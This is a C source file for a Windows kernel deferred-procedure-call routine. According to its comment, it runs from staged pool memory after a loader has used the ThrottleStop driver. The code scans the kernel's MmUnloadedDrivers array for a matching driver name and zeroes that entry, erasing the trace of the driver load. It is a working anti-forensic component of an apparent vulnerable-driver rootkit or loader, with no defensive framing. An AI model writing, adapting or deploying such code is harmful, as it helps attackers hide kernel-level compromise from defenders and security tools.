// dpc.c - runs from the pool tail 10s after staging to clear the MmUnloadedDrivers
// entry that gets written when ThrottleStop unloads. standalone, no imports.

#include "loader_abi.h"

typedef unsigned char  u8;
typedef unsigned short u16;
typedef unsigned int   u32;
typedef unsigned long long u64;

typedef struct _DPC_CTX {
    u64 unloaded_va;
    u16 name[24];
} DPC_CTX;

static int is_kva(u64 p) { return p >= 0xFFFF800000000000ULL && p < 0xFFFFFFFFFFFF0000ULL; }

__declspec(dllexport) void dpc_entry(void* dpc, void* ctx, void* a1, void* a2) {
    (void)dpc; (void)a1; (void)a2;
    DPC_CTX* c = (DPC_CTX*)ctx;
    if (!c) return;
    u64 arr_va = c->unloaded_va;
    if (!arr_va || !is_kva(arr_va)) return;
    u64 arr = *(volatile u64*)arr_va;
    if (!is_kva(arr)) return;

    u16 nchars = 0;
    while (nchars < 23 && c->name[nchars]) nchars++;
    if (!nchars) return;

    for (u32 i = 0; i < 50; i++) {
        u64 e = arr + (u64)i * 0x28;
        u16 len = *(volatile u16*)e;
        u64 buf = *(volatile u64*)(e + 8);
        if (!len || !buf) continue;
        if (!is_kva(buf) || len > 512 || (len & 1)) continue;
        u16 chars = (u16)(len / 2);
        if (chars < nchars) continue;
        u16* w = (u16*)buf + (chars - nchars);
        int match = 1;
        for (u16 j = 0; j < nchars; j++) {
            u16 x = w[j], y = c->name[j];
            if (x >= 'A' && x <= 'Z') x += 32;
            if (y >= 'A' && y <= 'Z') y += 32;
            if (x != y) { match = 0; break; }
        }
        if (!match) continue;
        u16* b = (u16*)buf;
        for (u16 j = 0; j < chars; j++) b[j] = 0;
        u8* eb = (u8*)e;
        for (u32 j = 0; j < 0x28; j++) eb[j] = 0;
    }
}
